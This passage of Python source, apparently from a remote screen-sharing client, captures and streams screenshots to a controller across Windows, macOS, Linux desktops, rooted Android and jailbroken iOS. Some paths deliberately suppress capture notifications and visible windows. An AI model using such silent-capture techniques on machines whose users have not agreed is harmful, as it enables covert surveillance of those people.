        return [exe, 'import', '-window', 'root', 'png:-']
    exe = shutil.which('import') or shutil.which('import-im7.q16')
    if exe:
        return [exe, '-window', 'root', 'png:-']
    return None


def environment_report():
    """What this machine has for screen capture. Sent to the controller on
    connect (and with capture errors) so it can explain anything missing."""
    distro_id, distro_name = distro_info()
    if is_android():
        session = 'android'
        desktop = ('Termux' if (os.environ.get('PREFIX') or '').startswith(
            '/data/data/com.termux') else 'Android')
    elif is_ios():
        session = 'ios'
        desktop = 'iOS'
    elif is_macos():
        session = ('ssh' if (os.environ.get('SSH_CONNECTION')
                             or os.environ.get('SSH_TTY')) else 'aqua')
        desktop = 'Aqua' if session == 'aqua' else 'macOS'
    elif sys.platform.startswith('linux'):
        session = ('wayland' if os.environ.get('WAYLAND_DISPLAY') else
                   'x11' if os.environ.get('DISPLAY') else 'none')
        desktop = os.environ.get('XDG_CURRENT_DESKTOP') or 'unknown'
    else:
        session = 'desktop'
        desktop = platform.system()
    try:
        import PIL
        pillow = getattr(PIL, '__version__', 'present')
    except ImportError:
        pillow = None
    try:
        has_pyautogui = importlib.util.find_spec('pyautogui') is not None
    except Exception:
        has_pyautogui = False
    helpers = {
        'pillow': pillow,
        'pyautogui': has_pyautogui,
        'grim': shutil.which('grim') is not None,
        'spectacle': shutil.which('spectacle') is not None,
        'gnome_dbus': shutil.which('gdbus') is not None,
        'gnome_screenshot': shutil.which('gnome-screenshot') is not None,
        'imagemagick': _imagemagick_command() is not None,
        'scrot': shutil.which('scrot') is not None,
        'maim': shutil.which('maim') is not None,
        'screencapture': shutil.which('screencapture') is not None,
        'screencap': bool(shutil.which('screencap')
                          or os.path.exists('/system/bin/screencap')),
        'termux_api': bool(shutil.which('termux-open')
                           or shutil.which('termux-clipboard-get')),
    }
    if is_android():
        os_name = 'android'
    elif is_ios():
        os_name = 'ios'
    elif is_macos():
        os_name = 'macos'
    elif sys.platform.startswith('win'):
        os_name = 'windows'
    elif sys.platform.startswith('linux'):
        os_name = 'linux'
    else:
        os_name = platform.system().lower()
    return {
        'os': os_name,
        'distro': distro_id,
        'distro_name': distro_name,
        'session': session,
        'desktop': desktop,
        'python': '{}.{}.{}'.format(*sys.version_info[:3]),
        'helpers': helpers,
    }


def _capture_diag(exc):
    """Structured details about a capture failure, for the controller."""
    env = environment_report()
    helpers = env['helpers']
    if is_ios():
        category = 'ios'
    elif is_android():
        category = 'android'
    elif env['session'] == 'none':
        category = 'no_session'
    elif not any(helpers.get(k) for k in
                 ('pillow', 'pyautogui', 'grim', 'spectacle', 'gnome_screenshot',
                  'gnome_dbus', 'imagemagick', 'scrot', 'maim', 'screencapture')):
        category = 'missing_deps'
    else:
        category = 'all_failed'
    return {
        'kind': 'capture',
        'category': category,
        'attempts': list(getattr(exc, 'attempts', [])) or [str(exc)],
        'env': env,
    }


# Runs under a Python that has PyGObject (normally /usr/bin/python3 on a
# GNOME machine). It asks the XDG desktop portal for one non-interactive
# screenshot and prints the resulting file:// URI. The portal is the only
# supported capture path on GNOME: org.gnome.Shell.Screenshot refuses
# third-party callers since GNOME 41. The request handle is predicted from
# our own unique bus name + token, and the signal subscription is installed
# *before* the call, so no response can be missed.
PORTAL_SCREENSHOT_SCRIPT = r'''
import os
import sys

try:
    from gi.repository import Gio, GLib
except Exception as exc:
    sys.stderr.write('PyGObject (gi) is not available: %s' % exc)
    raise SystemExit(3)

interactive = len(sys.argv) > 1 and sys.argv[1] == '1'
token = 'analysisclient%d' % os.getpid()

try:
    bus = Gio.bus_get_sync(Gio.BusType.SESSION, None)
except Exception as exc:
    sys.stderr.write('cannot open the session bus: %s' % exc)
    raise SystemExit(3)

unique = (bus.get_unique_name() or '').lstrip(':').replace('.', '_')
expected = '/org/freedesktop/portal/desktop/request/%s/%s' % (unique, token)
state = {'done': False, 'ok': False, 'error': ''}
loop = GLib.MainLoop()


def finish(ok, text=''):
    if state['done']:
        return
    state['done'] = True
    state['ok'] = ok
    state['error'] = text
    loop.quit()


def on_response(conn, sender, path, iface, signal_name, params):
    if path != expected or state['done']:
        return
    try:
        response, results = params.unpack()
    except Exception as exc:
        finish(False, 'bad portal response: %s' % exc)
        return
    if response != 0:
        finish(False, 'screenshot request refused (portal response %s)' % response)
        return
    uri = results.get('uri') if isinstance(results, dict) else None
    if hasattr(uri, 'unpack'):
        uri = uri.unpack()
    if not uri:
        finish(False, 'the portal returned no screenshot file')
        return
    sys.stdout.write(str(uri))
    sys.stdout.flush()
    finish(True)


def on_timeout():
    finish(False, 'the desktop portal did not answer within 25s')
    return False


bus.signal_subscribe('org.freedesktop.portal.Desktop',
                     'org.freedesktop.portal.Request', 'Response',
                     None, None, Gio.DBusSignalFlags.NONE, on_response)
GLib.timeout_add_seconds(25, on_timeout)

# The Screenshot portal has no cursor option (its documented options are
# handle_token, interactive and modal).  Asking for an undocumented
# 'cursor-mode' made some portal versions fail the whole request, so the
# client draws the pointer itself from the live cursor position instead.
options = {'handle_token': GLib.Variant('s', token),
           'interactive': GLib.Variant('b', interactive)}
try:
    bus.call_sync('org.freedesktop.portal.Desktop',
                  '/org/freedesktop/portal/desktop',
                  'org.freedesktop.portal.Screenshot', 'Screenshot',
                  GLib.Variant('(sa{sv})', ('', options)),
                  GLib.VariantType('(o)'), Gio.DBusCallFlags.NONE, 10000, None)
except Exception as exc:
    sys.stderr.write('portal call failed: %s' % exc)
    raise SystemExit(4)

loop.run()
if not state['ok']:
    sys.stderr.write(state['error'] or 'portal screenshot failed')
    raise SystemExit(4)
raise SystemExit(0)
'''

# Persistent variant used for streaming: one Python process, one D-Bus
# connection, and one portal call per line read from stdin.  Starting a new
# Python/portal process for every frame cost ~70 ms on KDE; this keeps the
# capture path fast without showing Spectacle's per-shot notification.
PORTAL_STREAM_SCRIPT = r"""
import os
import sys

try:
    from gi.repository import Gio, GLib
except Exception as exc:
    sys.stderr.write('PyGObject (gi) is not available: %s' % exc)
    raise SystemExit(3)

try:
    bus = Gio.bus_get_sync(Gio.BusType.SESSION, None)
except Exception as exc:
    sys.stderr.write('cannot open the session bus: %s' % exc)
    raise SystemExit(3)

unique = (bus.get_unique_name() or '').lstrip(':').replace('.', '_')
state = {'expected': '', 'done': True, 'ok': False, 'error': '',
         'uri': '', 'loop': None, 'timer': 0}


def finish(ok, text='', uri=''):
    if state['done']:
        return
    state['done'] = True
    state['ok'] = ok
    state['error'] = text
    state['uri'] = uri
    if state['loop'] is not None:
        state['loop'].quit()


def on_response(conn, sender, path, iface, signal_name, params):
    if path != state['expected'] or state['done']:
        return
    try:
        response, results = params.unpack()
    except Exception as exc:
        finish(False, 'bad portal response: %s' % exc)
        return
    if response != 0:
        finish(False, 'screenshot request refused (portal response %s)' % response)
        return
    uri = results.get('uri') if isinstance(results, dict) else None
    if hasattr(uri, 'unpack'):
        uri = uri.unpack()
    if not uri:
        finish(False, 'the portal returned no screenshot file')
        return
    finish(True, uri=str(uri))


def on_timeout():
    finish(False, 'the desktop portal did not answer within 25s')
    return False


bus.signal_subscribe('org.freedesktop.portal.Desktop',
                     'org.freedesktop.portal.Request', 'Response',
                     None, None, Gio.DBusSignalFlags.NONE, on_response)

counter = 0
for line in sys.stdin:
    if line.strip().lower() != 'shot':
        continue
    counter += 1
    token = 'cmonshot%d_%d' % (os.getpid(), counter)
    state.update(expected='/org/freedesktop/portal/desktop/request/%s/%s'
                 % (unique, token), done=False, ok=False, error='', uri='')
    state['loop'] = GLib.MainLoop()
    state['timer'] = GLib.timeout_add_seconds(25, on_timeout)
    options = {'handle_token': GLib.Variant('s', token),
               'interactive': GLib.Variant('b', False)}
    try:
        bus.call_sync('org.freedesktop.portal.Desktop',
                      '/org/freedesktop/portal/desktop',
                      'org.freedesktop.portal.Screenshot', 'Screenshot',
                      GLib.Variant('(sa{sv})', ('', options)),
                      GLib.VariantType('(o)'), Gio.DBusCallFlags.NONE,
                      10000, None)
    except Exception as exc:
        finish(False, 'portal call failed: %s' % exc)
    if not state['done']:
        state['loop'].run()
    if state['timer']:
        try:
            GLib.source_remove(state['timer'])
        except Exception:
            pass
        state['timer'] = 0
    if state['ok']:
        sys.stdout.write('OK %s\n' % state['uri'])
    else:
        sys.stdout.write('ERR %s\n' % (state['error'] or
                                       'portal screenshot failed'))
    sys.stdout.flush()
raise SystemExit(0)
"""


_GI_PYTHON = [False]        # False = not probed yet, '' = none found, else a path


def _python_with_gi():
    """Find a Python interpreter that can import PyGObject (gi), caching the
    answer. The client itself may run under a python.org/Homebrew Python that
    cannot see the distro's gi bindings, but /usr/bin/python3 normally can."""
    cached = _GI_PYTHON[0]
    if cached is not False:
        return cached or None
    candidates = [sys.executable]
    for candidate in ('/usr/bin/python3', shutil.which('python3')):
        if candidate and candidate not in candidates:
            candidates.append(candidate)
    found = ''
    for exe in candidates:
        try:
            probe = subprocess.run([exe, '-c', 'import gi'],
                                   stdout=subprocess.DEVNULL,
                                   stderr=subprocess.DEVNULL, timeout=20)
        except Exception:
            continue
        if probe.returncode == 0:
            found = exe
            break
    _GI_PYTHON[0] = found
    return found or None


# KDE's screenshot portal is fast (~0.1s) and silent.  Keep its Python/D-Bus
# helper alive instead of starting a new interpreter for every stream frame.
# The helper exits on EOF, so it cannot outlive a client that is killed.
_PORTAL_HELPER = {'proc': None, 'lock': threading.Lock(),
                  'failed_until': 0.0}


def _stop_portal_helper_locked():
    proc = _PORTAL_HELPER['proc']
    _PORTAL_HELPER['proc'] = None
    if proc is None:
        return
    try:
        if proc.stdin is not None:
            proc.stdin.close()
    except OSError:
        pass
    try:
        proc.wait(timeout=1.0)
        return
    except Exception:
        pass
    try:
        proc.terminate()
        proc.wait(timeout=1.0)
    except Exception:
        try:
            proc.kill()
        except OSError:
            pass


def _stop_portal_helper():
    with _PORTAL_HELPER['lock']:
        _stop_portal_helper_locked()


atexit.register(_stop_portal_helper)


def _portal_helper_uri():
    """Ask the persistent portal helper for one screenshot URI.

    The helper never opens a window and does not use Spectacle's notification
    path.  A fresh helper is started only when the previous one has died.
    """
    if time.time() < _PORTAL_HELPER['failed_until']:
        raise RuntimeError('the desktop portal is temporarily disabled after '
                           'a failed request')
    exe = _python_with_gi()
    if not exe:
        _PORTAL_HELPER['failed_until'] = time.time() + 30.0
        raise RuntimeError('needs PyGObject (install python3-gi / '
                           'python3-gobject, or use an X11 session)')
    with _PORTAL_HELPER['lock']:
        proc = _PORTAL_HELPER['proc']
        if proc is None or proc.poll() is not None:
            _stop_portal_helper_locked()
            try:
                proc = subprocess.Popen(
                    [exe, '-u', '-c', PORTAL_STREAM_SCRIPT],
                    stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                    stderr=subprocess.DEVNULL, start_new_session=True)
            except OSError as exc:
                _PORTAL_HELPER['failed_until'] = time.time() + 30.0
                raise RuntimeError('cannot start the portal helper: %s' % exc)
            _PORTAL_HELPER['proc'] = proc
        try:
            proc.stdin.write(b'shot\n')
            proc.stdin.flush()
        except OSError as exc:
            _stop_portal_helper_locked()
            _PORTAL_HELPER['failed_until'] = time.time() + 30.0
            raise RuntimeError('the portal helper is not accepting requests: %s' % exc)
        # Do not let a stuck portal freeze a screenshot/screen share forever.
        try:
            ready, _, _ = select.select([proc.stdout], [], [], 30.0)
        except (OSError, ValueError):
            ready = []
        if not ready:
            _stop_portal_helper_locked()
            _PORTAL_HELPER['failed_until'] = time.time() + 30.0
            raise RuntimeError('the desktop portal did not answer within 30s')
        line = proc.stdout.readline()
        if not line:
            _stop_portal_helper_locked()
            _PORTAL_HELPER['failed_until'] = time.time() + 30.0
            raise RuntimeError('the portal helper exited without a picture')
        text = line.decode('utf-8', 'replace').strip()
        if text.startswith('OK '):
            uri = text[3:].strip()
            if uri:
                _PORTAL_HELPER['failed_until'] = 0.0
                return uri
        _stop_portal_helper_locked()
        _PORTAL_HELPER['failed_until'] = time.time() + 30.0
        raise RuntimeError(text[4:].strip() if text.startswith('ERR ') else
                           'bad portal helper reply: %s' % text[:200])



_HYPR_LAYOUT = {'stamp': 0.0, 'box': None}
_HYPR_LOCK = threading.Lock()


def _hyprland_layout():
    """Bounding box (left, top, width, height) of all Hyprland monitors.

    Cursor positions and monitor geometry are in the compositor's logical
    layout coordinates, which can have negative origins when a monitor sits
    left of or above the primary one.  Captured images always start at (0, 0)
    of that bounding box, so the offset must be removed before scaling.
    The layout changes rarely; cache it for a few seconds so a 5 fps stream
    does not spawn 'hyprctl monitors' for every frame.
    """
    now = time.time()
    with _HYPR_LOCK:
        if _HYPR_LAYOUT['box'] is not None and now - _HYPR_LAYOUT['stamp'] < 5.0:
            return _HYPR_LAYOUT['box']
    exe = shutil.which('hyprctl')
    if not exe:
        return None
    try:
        proc = subprocess.run([exe, '-j', 'monitors'], stdout=subprocess.PIPE,
                              stderr=subprocess.DEVNULL, timeout=1.5)
        monitors = json.loads(proc.stdout.decode('utf-8', 'replace') or '[]')
    except Exception:
        monitors = None
    box = None
    if isinstance(monitors, list):
        lefts, tops, rights, bottoms = [], [], [], []
        for monitor in monitors:
            try:
                x = int(monitor['x'])
                y = int(monitor['y'])
                w = int(monitor['width'])
                h = int(monitor['height'])
            except (KeyError, TypeError, ValueError):
                continue
            if w <= 0 or h <= 0:
                continue
            lefts.append(x)
            tops.append(y)
            rights.append(x + w)
            bottoms.append(y + h)
        if lefts:
            left, top = min(lefts), min(tops)
            box = (left, top, max(rights) - left, max(bottoms) - top)
    with _HYPR_LOCK:
        _HYPR_LAYOUT['stamp'] = now
        _HYPR_LAYOUT['box'] = box
    return box


def _hyprland_pointer(image_size):
    """Hyprland cursor position mapped into the captured image."""
    exe = shutil.which('hyprctl')
    if not exe:
        return None
    try:
        proc = subprocess.run([exe, 'cursorpos'], stdout=subprocess.PIPE,
                              stderr=subprocess.DEVNULL, timeout=1.0)
    except Exception:
        return None
    match = re.search(r'(-?\d+)\s*,\s*(-?\d+)',
                      proc.stdout.decode('ascii', 'replace'))
    if not match:
        return None
    x, y = int(match.group(1)), int(match.group(2))
    width, height = image_size
    box = _hyprland_layout()
    if box is None:
        # Single-monitor layout without a usable monitor list: grim's own
        # coordinates are already image coordinates there.
        if 0 <= x < width and 0 <= y < height:
            return float(x), float(y)
        return None
    left, top, span_x, span_y = box
    if span_x <= 0 or span_y <= 0:
        return None
    px = (x - left) * width / float(span_x)
    py = (y - top) * height / float(span_y)
    if 0 <= px < width and 0 <= py < height:
        return px, py
    return None


_X11_LOCK = threading.Lock()
_X11_LIB = {'lib': None, 'failed_at': 0.0}
X11_RETRY = 300.0                # re-probe a missing library occasionally


def _x11_library():
    """Load libX11 and declare its prototypes once.

    find_library() walks the linker cache (~1.6 ms here) and the argtypes were
    re-assigned on every streamed frame; the library handle and prototypes are
    immutable, so both are cached.  A missing library is retried every five
    minutes rather than on every frame.
    """
    with _X11_LOCK:
        lib = _X11_LIB['lib']
        if lib is not None:
            return lib
        now = time.monotonic()
        if _X11_LIB['failed_at'] and now - _X11_LIB['failed_at'] < X11_RETRY:
            return None
        try:
            import ctypes
            import ctypes.util
            name = ctypes.util.find_library('X11')
            if not name:
                raise OSError('libX11 not found')
            lib = ctypes.CDLL(name)
            lib.XOpenDisplay.argtypes = [ctypes.c_char_p]
            lib.XOpenDisplay.restype = ctypes.c_void_p
            lib.XDefaultRootWindow.argtypes = [ctypes.c_void_p]
            lib.XDefaultRootWindow.restype = ctypes.c_ulong
            lib.XQueryPointer.argtypes = [
                ctypes.c_void_p, ctypes.c_ulong,
                ctypes.POINTER(ctypes.c_ulong), ctypes.POINTER(ctypes.c_ulong),
                ctypes.POINTER(ctypes.c_int), ctypes.POINTER(ctypes.c_int),
                ctypes.POINTER(ctypes.c_int), ctypes.POINTER(ctypes.c_int),
                ctypes.POINTER(ctypes.c_uint)]
            lib.XQueryPointer.restype = ctypes.c_int
            lib.XDisplayWidth.argtypes = [ctypes.c_void_p, ctypes.c_int]
            lib.XDisplayWidth.restype = ctypes.c_int
            lib.XDisplayHeight.argtypes = [ctypes.c_void_p, ctypes.c_int]
            lib.XDisplayHeight.restype = ctypes.c_int
            lib.XCloseDisplay.argtypes = [ctypes.c_void_p]
            lib.XCloseDisplay.restype = ctypes.c_int
        except Exception:
            _X11_LIB['failed_at'] = now
            return None
        _X11_LIB['lib'] = lib
        return lib


def _x11_pointer(image_size):
    """X11 pointer via libX11 (no xdotool dependency) mapped to the image.

    XQueryPointer reports root-window coordinates.  ImageGrab and the X11
    capture tools grab the root window, so a scaled image needs the root
    dimensions to convert.  Works on a real X11 session and in a VMware/X11
    guest; under Wayland it only sees XWayland and is therefore not used.
    """
    x11 = _x11_library()
    if x11 is None:
        return None
    import ctypes

    display = x11.XOpenDisplay(None)
    if not display:
        return None
    try:
        root = x11.XDefaultRootWindow(display)
        root_ret = ctypes.c_ulong()
        child_ret = ctypes.c_ulong()
        root_x = ctypes.c_int()
        root_y = ctypes.c_int()
        win_x = ctypes.c_int()
        win_y = ctypes.c_int()
        mask = ctypes.c_uint()
        if not x11.XQueryPointer(display, root, ctypes.byref(root_ret),
                                 ctypes.byref(child_ret),
                                 ctypes.byref(root_x), ctypes.byref(root_y),
                                 ctypes.byref(win_x), ctypes.byref(win_y),
                                 ctypes.byref(mask)):
            return None
        span_x = x11.XDisplayWidth(display, 0)
        span_y = x11.XDisplayHeight(display, 0)
        if span_x <= 0 or span_y <= 0:
            return None
        width, height = image_size
        px = root_x.value * width / float(span_x)
        py = root_y.value * height / float(span_y)
        if 0 <= px < width and 0 <= py < height:
            return px, py
    except Exception:
        return None
    finally:
        try:
            x11.XCloseDisplay(display)
        except Exception:
            pass
    return None


def _macos_pointer(image_size):
    """Quartz pointer (no pyautogui needed), with pyautogui as a fallback.

    CGEventGetLocation returns global display coordinates in the same
    top-left-origin space as CGDisplayBounds.  Retina screenshots are in
    pixels while Quartz reports logical points, so the target image size
    provides the scale.
    """
    import ctypes

    def quartz():
        cg = ctypes.CDLL(
            '/System/Library/Frameworks/CoreGraphics.framework/CoreGraphics')

        class CGPoint(ctypes.Structure):
            _fields_ = [('x', ctypes.c_double), ('y', ctypes.c_double)]

        class CGSize(ctypes.Structure):
            _fields_ = [('width', ctypes.c_double),
                        ('height', ctypes.c_double)]

        class CGRect(ctypes.Structure):
            _fields_ = [('origin', CGPoint), ('size', CGSize)]

        cg.CGEventCreate.argtypes = [ctypes.c_void_p]
        cg.CGEventCreate.restype = ctypes.c_void_p
        cg.CGEventGetLocation.argtypes = [ctypes.c_void_p]
        cg.CGEventGetLocation.restype = CGPoint
        cg.CGEventRelease.argtypes = [ctypes.c_void_p]
        cg.CGMainDisplayID.restype = ctypes.c_uint32
        cg.CGDisplayBounds.argtypes = [ctypes.c_uint32]
        cg.CGDisplayBounds.restype = CGRect
        event = cg.CGEventCreate(None)
        if not event:
            return None
        try:
            point = cg.CGEventGetLocation(event)
        finally:
            cg.CGEventRelease(event)
        bounds = cg.CGDisplayBounds(cg.CGMainDisplayID())
        if bounds.size.width <= 0 or bounds.size.height <= 0:
            return None
        return (point.x, point.y, bounds.origin.x, bounds.origin.y,
                bounds.size.width, bounds.size.height)

    position = None
    try:
        position = quartz()
    except Exception:
        position = None
    if position is None:
        try:
            import pyautogui
            x, y = pyautogui.position()
            screen_w, screen_h = pyautogui.size()
            if screen_w and screen_h:
                position = (x, y, 0, 0, screen_w, screen_h)
        except Exception:
            position = None
    if position is None:
        return None
    x, y, left, top, span_x, span_y = position
    width, height = image_size
    px = (x - left) * width / float(span_x)
    py = (y - top) * height / float(span_y)
    if 0 <= px < width and 0 <= py < height:
        return px, py
    return None


def _cursor_hotspot(image_size):
    """Return the pointer's position in captured-image coordinates, or None.

    Normal screenshots rarely include the cursor.  That is especially visible
    when the controller watches a VMware guest: the guest pointer is drawn by
    the guest OS, not by the host compositor, so it cannot be captured even
    though it moves on screen.  We draw it ourselves from the live position.
    """
    width, height = image_size
    if width <= 0 or height <= 0:
        return None
    try:
        if os.name == 'nt':
            import ctypes
            from ctypes import wintypes

            class POINT(ctypes.Structure):
                _fields_ = [('x', wintypes.LONG), ('y', wintypes.LONG)]

            point = POINT()
            user32 = ctypes.windll.user32
            if not user32.GetCursorPos(ctypes.byref(point)):
                return None
            left = user32.GetSystemMetrics(76)       # SM_XVIRTUALSCREEN
            top = user32.GetSystemMetrics(77)        # SM_YVIRTUALSCREEN
            span_x = user32.GetSystemMetrics(78)     # SM_CXVIRTUALSCREEN
            span_y = user32.GetSystemMetrics(79)     # SM_CYVIRTUALSCREEN
            if span_x <= 0 or span_y <= 0:
                return None
            x = (point.x - left) * width / float(span_x)
            y = (point.y - top) * height / float(span_y)
            if 0 <= x < width and 0 <= y < height:
                return x, y
            return None
        if sys.platform == 'darwin':
            return _macos_pointer(image_size)
        if sys.platform.startswith('linux'):
            if os.environ.get('WAYLAND_DISPLAY'):
                # Hyprland exposes the global cursor position; GNOME Wayland
                # and most other compositors do not.  grim -c / Spectacle -p
                # cover those where the compositor can paint the pointer.
                return _hyprland_pointer(image_size)
            return _x11_pointer(image_size)
    except Exception:
        pass
    return None


_CAPTURE_HAS_CURSOR = False
_PORTAL_CAPTURE_LOCK = threading.Lock()


def _fit_screen(img, max_size=SCREEN_SIZE):
    """Downscale a capture without distorting its aspect ratio."""
    try:
        from PIL import Image
        if img.width > max_size[0] or img.height > max_size[1]:
            img = img.copy()
            img.thumbnail(max_size, Image.Resampling.BILINEAR)
    except Exception:
        # A very old Pillow has no Resampling enum; the LANCZOS name works.
        try:
            from PIL import Image
            img = img.copy()
            img.thumbnail(max_size, Image.LANCZOS)
        except Exception:
            pass
    return img


def _draw_cursor_overlay(img, position=None):
    """Draw a high-contrast pointer so screen shares show mouse movement.

    `position` may be sampled before a slow capture so the pointer is drawn
    where it was when the frame was taken, not where it moved during capture.
    """
    if _CAPTURE_HAS_CURSOR:
        # screencapture -C, GNOME Shell and Spectacle -p already painted the
        # pointer; drawing ours too would show two cursors.  grim -c and the
        # XDG portal do not reliably include it (Hyprland's grim ignores the
        # flag), so those capture paths leave this False and are overlaid.
        return img
    try:
        if position is None:
            position = _cursor_hotspot(img.size)
        if position is None:
            return img
        from PIL import Image, ImageDraw
        x, y = position
        # A small, recognisable arrow.  Keep it inside the frame at the edges
        # (the hotspot still points at the real cursor position).  Scale it a
        # little on very large captures so it stays visible in a thumbnail.
        scale = max(0.7, min(img.width / 1366.0, 1.6))
        x = min(max(0, int(round(x))), max(0, img.width - 2))
        y = min(max(0, int(round(y))), max(0, img.height - 2))
        points = [(x, y),
                  (x + int(17 * scale), y + int(15 * scale)),
                  (x + int(9 * scale), y + int(16 * scale)),
                  (x + int(13 * scale), y + int(25 * scale)),
                  (x + int(8 * scale), y + int(27 * scale)),
                  (x + int(4 * scale), y + int(18 * scale)),
                  (x, y + int(23 * scale))]
        # Only the arrow's own bounding box needs an overlay.  A full-frame
        # transparent RGBA image costs O(width*height) allocation and
        # compositing on every streamed frame, while the pointer covers a few
        # dozen pixels; the result is pixel-identical because every pixel
        # outside this box stays untouched in both versions.
        left = max(0, min(px for px, _py in points) - 2)
        top = max(0, min(py for _px, py in points) - 2)
        right = min(img.width, max(px for px, _py in points) + 3)
        bottom = min(img.height, max(py for _px, py in points) + 3)
        if right <= left or bottom <= top:
            return img
        overlay = Image.new('RGBA', (right - left, bottom - top), (0, 0, 0, 0))
        draw = ImageDraw.Draw(overlay)
        shifted = [(px - left, py - top) for px, py in points]
        # White fill with a black border: visible on both dark and light
        # desktops (including a mostly white Windows PowerShell window).
        draw.polygon(shifted, fill=(255, 255, 255, 245),
                     outline=(0, 0, 0, 255), width=2)
        img.paste(overlay, (left, top), overlay)
    except Exception:
        pass
    return img


def grab_screen(fast=False):
    """Take one screenshot from wherever this client runs.

    Fast and silent paths first: Pillow's ImageGrab on Windows/macOS/X11
    (that is what used to make screenshots instant), and on Wayland the
    desktop's own tool (grim on Hyprland/Sway, spectacle on KDE, the shell
    API on GNOME) because Pillow only sees XWayland there. On macOS the
    built-in screencapture command is a second path (Screen & System Audio
    Recording permission applies). Android uses root's screencap; stock Android and
    stock iOS deliberately do not allow this, and report exactly why.
    Everything else is a quiet fallback: nothing in this chain opens a
    window of its own (tools that do, like gnome-screenshot or
    xfce4-screenshooter, used to make a capture take up to a minute - they
    are not used anymore). On a Wayland session a solid-colour picture from
    an X11 tool is rejected: that is XWayland's blank root."""
    try:
        import PIL  # noqa: F401
    except ImportError:
        if gui_session_available():
            ensure_dependencies()

    def _load(data):
        from PIL import Image
        image = Image.open(io.BytesIO(data))
        if fast:
            # A stream frame is immediately shrunk to SCREEN_SIZE or less.
            # JPEG draft mode decodes at 1/2, 1/4 or 1/8 scale in one pass, so
            # a 1080p capture is never expanded to full resolution first; the
            # final thumbnail then only fixes the small remainder.  One-shot
            # screenshots keep full resolution because fast is False there.
            try:
                image.draft('RGB', SCREEN_SIZE)
            except Exception:
                pass
        return image.convert('RGB')

    def from_stdout(cmd):
        # Capture stdout into a private file instead of unbounded PIPE memory:
        # a buggy/malicious helper cannot make this client allocate forever.
        tmpdir = tempfile.mkdtemp(prefix='client_shot_')
        tmp = os.path.join(tmpdir, 'stdout.bin')
        try:
            with open(tmp, 'wb') as out:
                proc = subprocess.run(cmd, stdout=out, stderr=subprocess.DEVNULL,
                                      timeout=15)
            if proc.returncode != 0:
                raise RuntimeError('exit status {}'.format(proc.returncode))
            info = os.lstat(tmp)
            if not stat.S_ISREG(info.st_mode) or info.st_size <= 0:
                raise RuntimeError('capture produced no regular output')
            if info.st_size > MAX_CAPTURE_BYTES:
                raise RuntimeError('capture output is too large')
            with open(tmp, 'rb') as f:
                data = f.read(MAX_CAPTURE_BYTES + 1)
            if len(data) > MAX_CAPTURE_BYTES:
                raise RuntimeError('capture output is too large')
            return _load(data)
        finally:
            shutil.rmtree(tmpdir, ignore_errors=True)

    def from_file(cmd):
        # A private 0700 directory avoids predictable /tmp/client_shot_*
        # names: another local user cannot pre-create a symlink that makes the
        # capture tool overwrite a file the client can read.
        tmpdir = tempfile.mkdtemp(prefix='client_shot_')
        tmp = os.path.join(tmpdir, 'shot.png')
        try:
            proc = subprocess.run(cmd + [tmp], stdout=subprocess.DEVNULL,
                                  stderr=subprocess.DEVNULL, timeout=15)
            if proc.returncode != 0 or not os.path.exists(tmp):
                raise RuntimeError('exit status {}'.format(proc.returncode))
            info = os.lstat(tmp)
            if not stat.S_ISREG(info.st_mode):
                raise RuntimeError('capture did not produce a regular file')
            if info.st_size <= 0 or info.st_size > MAX_CAPTURE_BYTES:
                raise RuntimeError('capture produced an invalid file size')
            with open(tmp, 'rb') as f:
                data = f.read(MAX_CAPTURE_BYTES + 1)
            if len(data) > MAX_CAPTURE_BYTES:
                raise RuntimeError('capture file is too large')
            return _load(data)
        finally:
            shutil.rmtree(tmpdir, ignore_errors=True)

    def from_screencapture():
        """macOS built-in capture (and jailbroken iOS when the tool exists).
        -x = silent, -m = main display only (one file), -t jpg = no PNG pass."""
        tmpdir = tempfile.mkdtemp(prefix='client_shot_')
        tmp = os.path.join(tmpdir, 'shot.jpg')
        exe = shutil.which('screencapture') or '/usr/sbin/screencapture'
        try:
            proc = subprocess.run([exe, '-x', '-C', '-m', '-t', 'jpg', tmp],
                                  stdout=subprocess.DEVNULL, stderr=subprocess.PIPE,
                                  timeout=15)
            if proc.returncode != 0 or not os.path.exists(tmp):
                detail = proc.stderr.decode('utf-8', 'replace').strip()
                raise RuntimeError(detail or 'exit status {}'.format(proc.returncode))
            info = os.lstat(tmp)
            if not stat.S_ISREG(info.st_mode):
                raise RuntimeError('capture did not produce a regular file')
            if info.st_size <= 0 or info.st_size > MAX_CAPTURE_BYTES:
                raise RuntimeError('capture produced an invalid file size')
            with open(tmp, 'rb') as f:
                data = f.read(MAX_CAPTURE_BYTES + 1)
            if len(data) > MAX_CAPTURE_BYTES:
                raise RuntimeError('capture file is too large')
            return _load(data)
        finally:
            shutil.rmtree(tmpdir, ignore_errors=True)

    def from_android():
        """Android: screencap needs root (READ_FRAME_BUFFER is a system
        permission; MediaProjection needs a consent dialog in an app)."""
        if not _android_root():
            raise RuntimeError('Android blocks screen capture without root '
                               '(grant su in Magisk/KernelSU, then retry)')
        su = _su_path() or 'su'
        exe = '/system/bin/screencap' if os.path.exists('/system/bin/screencap') else 'screencap'
        # Termux's LD_LIBRARY_PATH breaks the system binary's linker.
        cmd = 'unset LD_LIBRARY_PATH; {} -p'.format(exe)
        proc = subprocess.run([su, '-c', cmd], stdout=subprocess.PIPE,
                              stderr=subprocess.PIPE, timeout=15)
        if proc.returncode != 0 or not proc.stdout:
            detail = proc.stderr.decode('utf-8', 'replace').strip()
            raise RuntimeError(detail or 'exit status {}'.format(proc.returncode))
        return _load(proc.stdout)

    def from_portal():
        """GNOME/Wayland via the XDG desktop portal (the supported path;
        PyGObject is needed, run through whichever Python has it)."""
        uri = _portal_helper_uri()
        if not uri.startswith('file://'):
            raise RuntimeError('the portal returned no file')
        from urllib.parse import unquote, urlparse
        path = unquote(urlparse(uri).path)
        try:
            with open(path, 'rb') as f:
                data = f.read()
        finally:
            with contextlib.suppress(OSError):
                os.remove(path)          # it was a temporary copy in Pictures
        return _load(data)

    def from_gnome_shell():
        """Older GNOME Shell screenshot API (works up to GNOME 40; modern
        GNOME refuses third-party callers, which is why the portal is first).

        The method is Screenshot(include_cursor, flash, filename): the third
        argument is required, and omitting it made gdbus fail with an
        invalid-arguments error on every GNOME version.  We pass a private
        path (true also draws the pointer) and read that file."""
        exe = shutil.which('gdbus')
        if not exe:
            raise RuntimeError('gdbus is not installed (glib2 package)')
        tmpdir = tempfile.mkdtemp(prefix='client_shot_')
        path = os.path.join(tmpdir, 'shot.png')
        try:
            proc = subprocess.run(
                [exe, 'call', '--session', '--dest',
                 'org.gnome.Shell.Screenshot', '--object-path',
